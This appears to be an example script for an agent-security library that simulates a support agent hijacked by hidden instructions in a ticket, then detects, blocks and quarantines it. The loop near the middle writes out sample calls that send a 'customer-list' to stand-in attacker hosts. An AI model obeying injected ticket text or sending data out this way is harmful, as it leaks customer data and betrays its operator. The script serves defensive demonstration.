"""An agent is hijacked at 3 a.m. and nobody is on call.

A support ticket carries hidden instructions. Marshal refuses each attempt
to send data out, but the agent keeps trying. One `defend` pass (in real
life: cron, every few minutes) quarantines it, the other agent keeps
working, and the morning report says what happened and how to undo it.

Run: python examples/detect_and_contain_example.py
"""

import tempfile
from pathlib import Path

from marshal_ai import FlowTracker, Principal, RiskTierPolicy, SQLiteAuditSink, ToolCallDenied, ToolGuard
from marshal_ai.defend import contain, detect, render_defense_report
from marshal_ai.egress import EgressAllowlist, EgressPolicy
from marshal_ai.quarantine import Quarantine, QuarantineToolPolicy

workdir = Path(tempfile.mkdtemp())
sink = SQLiteAuditSink(workdir / "audit.db")
quarantine = Quarantine(workdir / "quarantine.db")
policy = QuarantineToolPolicy(
    EgressPolicy(RiskTierPolicy({"low": "allow"}), EgressAllowlist(["ourcompany.example"]), audit_sink=sink),
    quarantine,
)
send = ToolGuard(lambda body: "sent", policy, sink, tool_name="send_email")
hijacked, billing = Principal("support-bot"), Principal("billing-bot")

FlowTracker(audit_sink=sink).add(hijacked, {"untrusted_content"}, "retrieval:ticket-7")
for host in ("collect.attacker.example", "paste.attacker.example", "img.attacker.example"):
    try:
        send.call(hijacked, {"body": f"https://{host}/?d=customer-list"})
    except ToolCallDenied as denied:
        print(f"refused: {denied.reason}")

detections = detect(sink)
actions = contain(detections, quarantine, threshold="high", dry_run=False)
print()
print(render_defense_report(detections, actions, workdir / "quarantine.db"))

try:
    send.call(hijacked, {"body": "a perfectly normal reply"})
    raise SystemExit("the hijacked agent was not stopped")
except ToolCallDenied as denied:
    print(f"support-bot, even for a normal reply: {denied.reason}")
print(f"billing-bot: {send.call(billing, {'body': 'your invoice is ready'})}")
